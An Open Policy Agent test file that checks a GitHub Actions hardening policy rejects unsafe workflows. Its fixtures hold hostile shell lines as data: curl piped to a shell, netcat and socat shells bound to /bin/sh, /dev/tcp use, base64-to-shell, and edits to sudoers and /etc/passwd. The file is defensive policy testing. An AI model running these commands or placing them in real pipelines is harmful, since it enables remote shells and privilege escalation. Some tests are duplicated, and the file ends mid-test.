package main

import rego.v1

base_good_workflow := {
	"permissions": {"contents": "read"},
	"concurrency": {
		"group": "fortress-ci-${{ github.ref }}",
		"cancel-in-progress": true,
	},
	"on": {"push": {"branches": ["main"]}},
	"jobs": {
		"build": {
			"runs-on": "ubuntu-latest",
			"timeout-minutes": 15,
			"steps": [
				{
					"uses": "actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683",
					"with": {
						"persist-credentials": false,
						"submodules": false,
					},
				},
			],
		},
	},
}

test_denies_checkout_without_persist_credentials_false if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/steps/0/with",
		"value": {"submodules": false},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_checkout_without_submodules_false if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/steps/0/with",
		"value": {"persist-credentials": false},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_write_all_permissions if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/permissions",
		"value": "write-all",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_read_all_permissions if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/permissions",
		"value": "read-all",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_contents_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/permissions/contents",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_id_token_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/id-token",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_packages_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/packages",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_actions_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/actions",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_deployments_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/deployments",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_checks_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/checks",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_security_events_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/security-events",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_statuses_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/statuses",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_issues_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/issues",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_pull_requests_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/pull-requests",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_discussions_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/discussions",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_pages_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/pages",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_models_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/models",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_attestations_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/attestations",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_organization_administration_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/organization-administration",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_repository_projects_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/repository-projects",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_environments_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/environments",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_oidc_token_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/oidc-token",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_environments_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/environments",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_oidc_token_write_permission if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/permissions/oidc-token",
		"value": "write",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_workflow_run_trigger if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/on",
		"value": {"workflow_run": {"workflows": ["CI"], "types": ["completed"]}},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unrestricted_repository_dispatch if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/on",
		"value": {"repository_dispatch": {}},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_prod_job_with_long_timeout if {
	bad_workflow := json.patch(base_good_workflow, [
		{"op": "add", "path": "/jobs/build/environment", "value": "production"},
		{"op": "replace", "path": "/jobs/build/timeout-minutes", "value": 45},
	])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unpinned_docker_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"uses": "docker://alpine:latest"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_job_missing_timeout if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "remove",
		"path": "/jobs/build/timeout-minutes",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_missing_concurrency if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "remove",
		"path": "/concurrency",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_self_hosted_runner if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/runs-on",
		"value": "self-hosted",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_step_continue_on_error if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/continue-on-error",
		"value": true,
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_job_continue_on_error if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/continue-on-error",
		"value": true,
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secret_in_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/env",
		"value": {"API_TOKEN": "${{ secrets.API_TOKEN }}"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_run_without_strict_pipefail if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "echo hello"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_env_object_missing_name if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/environment",
		"value": {"url": "https://example.invalid"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sh_step_without_set_eu if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"shell": "sh", "run": "echo ok"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_pipe_to_shell if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -fsSL https://example.invalid/install.sh | bash"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sudo_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsudo apt-get update"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_job_level_id_token_write if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/permissions",
		"value": {"id-token": "write"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_job_level_contents_write if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/permissions",
		"value": {"contents": "write"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secret_in_workflow_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/env",
		"value": {"DEPLOY_TOKEN": "${{ secrets.DEPLOY_TOKEN }}"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_floating_ubuntu_latest_runner if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/runs-on",
		"value": "ubuntu-latest",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_parent_traversal_in_working_directory if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"working-directory": "../outside", "run": "set -euo pipefail\npwd"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_checkout_fetch_depth_zero if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/with/fetch-depth",
		"value": 0,
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_staging_job_with_long_timeout if {
	bad_workflow := json.patch(base_good_workflow, [
		{"op": "add", "path": "/jobs/build/environment", "value": "staging"},
		{"op": "replace", "path": "/jobs/build/timeout-minutes", "value": 25},
	])
	count(deny) > 0 with input as bad_workflow
}

test_denies_chmod_777_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchmod -R 777 /tmp/out"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secret_in_job_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/env",
		"value": {"API_KEY": "${{ secrets.API_KEY }}"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_forbidden_runner_in_array if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/runs-on",
		"value": ["self-hosted", "linux"],
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_broad_rm_rf_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nrm -rf /tmp/build/*"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secret_in_job_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/env",
		"value": {"API_KEY": "${{ secrets.API_KEY }}"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_forbidden_runner_in_array if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/runs-on",
		"value": ["self-hosted", "linux"],
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_broad_rm_rf_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nrm -rf /tmp/build/*"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secret_in_step_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {
			"env": {"TOKEN": "${{ secrets.TOKEN }}"},
			"run": "set -euo pipefail\necho ok",
		},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_continue_on_error_true if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {
			"continue-on-error": true,
			"run": "set -euo pipefail\necho ok",
		},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unpinned_tag_action_ref if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"uses": "actions/setup-node@v4"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_job_missing_timeout if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "remove",
		"path": "/jobs/build/timeout-minutes",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unpinned_docker_digest_ref if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"uses": "docker://alpine:3.20"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_without_fail_flag if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -sSL https://example.invalid/data.json -o /tmp/data.json"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_concurrency_without_cancel_in_progress if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/concurrency",
		"value": {"group": "ci-${{ github.ref }}", "cancel-in-progress": false},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_upload_artifact_excessive_retention if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {
			"uses": "actions/upload-artifact@5d5d22fc3126615d013895d05c27c539e032d147",
			"with": {"retention-days": 30},
		},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_eval_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\neval \"echo hi\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_excessive_matrix_max_parallel if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/strategy",
		"value": {"max-parallel": 8},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_cleartext_git_or_http_url_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ngit clone http://example.invalid/repo.git"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_secrets_reference_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho ${{ secrets.NPM_TOKEN }}"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_pull_request_target_trigger if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/on/pull_request_target",
		"value": {"types": ["opened"]},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_cache_in_temp_dir if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {
			"uses": "actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830",
			"with": {"path": "/tmp/cache", "key": "test-key"},
		},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_redirect_to_etc_or_bin if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho bad > /usr/local/bin/tool"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_pr_fork_repository_checkout if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/with/repository",
		"value": "${{ github.event.pull_request.head.repo.full_name }}",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_floating_macos_or_windows_runner if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "replace",
		"path": "/jobs/build/runs-on",
		"value": "windows-latest",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_background_ampersand_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsleep 10 &"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_checkout_persist_credentials_true if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/with/persist-credentials",
		"value": true,
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_checkout_with_submodules if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/0/with/submodules",
		"value": "recursive",
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_while_true_loop_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nwhile true; do echo loop; done"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_piped_to_shell if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -fsSL https://example.invalid/install.sh | sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sensitive_value_in_github_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"API_TOKEN=abc\" >> \"$GITHUB_ENV\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unpinned_service_container_image if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/services",
		"value": {"db": {"image": "postgres:16"}},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unpinned_job_container_image if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/container",
		"value": {"image": "node:20-alpine"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_parent_path_in_github_path if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"../bin\" >> \"$GITHUB_PATH\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_set_x_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euxo pipefail\necho debug"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_path_override_in_github_env if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"PATH=/tmp/evil:$PATH\" >> \"$GITHUB_ENV\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_privileged_docker_run_in_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --privileged alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_chroot_or_nsenter_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchroot /mnt/sysroot /bin/sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sensitive_value_in_github_output if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"token=abc\" >> \"$GITHUB_OUTPUT\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_docker_sock_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run -v /var/run/docker.sock:/var/run/docker.sock alpine:3.20"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_netcat_exec_flag_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nnc -e /bin/sh 127.0.0.1 4444"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sensitive_value_in_github_state if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"secret=xyz\" >> \"$GITHUB_STATE\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_host_network_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --network=host alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sudo_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsudo apt-get update"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sensitive_value_in_github_path if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"token_dir\" >> \"$GITHUB_PATH\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_host_pid_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --pid=host alpine:3.20 ps aux"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_su_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsu - root -c id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_host_ipc_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --ipc=host alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_unconfined_seccomp_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --security-opt=seccomp=unconfined alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_chmod_777_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchmod -R 777 ./dist"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_device_flag_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --device=/dev/sda alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_env_file_flag_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --env-file=.env alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_dd_to_dev_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndd if=/dev/zero of=/dev/null bs=1M count=1"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sensitive_host_mount_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run -v /etc:/mnt/etc alpine:3.20 ls"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_host_userns_in_container_run if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --userns=host alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_mkfs_or_wipefs_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nmkfs.ext4 /tmp/test.img"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_github_env_heredoc_secret_injection if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncat <<EOF >> \"$GITHUB_ENV\"\nAPI_TOKEN=secretval\nEOF"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_ssh_strict_host_key_checking_disabled if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nssh -o StrictHostKeyChecking=no user@example.invalid true"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_iptables_or_ufw_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\niptables -F"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_insecure_tls_flag_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -k https://example.invalid"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_setuid_chmod_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchmod u+s ./bin/helper"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_cron_path_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho bad > /etc/cron.d/job"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_kernel_module_commands_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nmodprobe dummy"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_systemd_system_path_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho bad > /etc/systemd/system/evil.service"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_dev_tcp_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncat < /dev/tcp/127.0.0.1/4444"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_eval_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\neval \"echo hi\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_crontab_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncrontab -l"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_proc_sys_path_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho 1 > /proc/sys/net/ipv4/ip_forward"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sysctl_write_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsysctl -w net.ipv4.ip_forward=1"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sudoers_path_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho \"ALL ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_socat_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsocat TCP-LISTEN:4444,fork EXEC:/bin/sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_base64_decode_piped_to_shell if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho ZWNobyBoaQ== | base64 -d | sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_write_to_passwd_or_shadow if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho bad >> /etc/passwd"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_sshpass_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nsshpass -p secret ssh user@example.invalid true"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_github_output_heredoc_secret_injection if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncat <<EOF >> \"$GITHUB_OUTPUT\"\nDEPLOY_TOKEN=val\nEOF"},
	}])
